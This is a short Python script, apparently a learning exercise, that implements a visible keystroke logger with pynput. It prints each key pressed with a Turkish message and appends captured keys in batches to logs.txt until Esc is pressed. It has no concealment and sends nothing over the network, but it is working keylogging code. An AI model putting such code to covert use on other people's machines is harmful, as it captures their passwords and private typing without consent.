# -*- coding: utf-8 -*-
"""
Created on Sat Dec 23 13:34:27 2023

@author: Aqueak
"""

from pynput.keyboard import Key, Listener

count = 0
keys = []

def on_press(key):
    global keys, count
    keys.append(key)
    count += 1 # count = count + 1
    print("{0} tuşuna basıldı!".format(str(key)))

    if count >= 10:
        write_file(keys)
        keys = []
        count = 0

def write_file(keys):
    with open("logs.txt", "a") as file:
        for key in keys:
            k = str(key).replace("'", "")
            if k.find("space") > 0:
                file.write("\n")
            elif k.find("Key"):
                file.write(str(k))

def on_release(key):
    if key == Key.esc:
        return False

with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
    
    
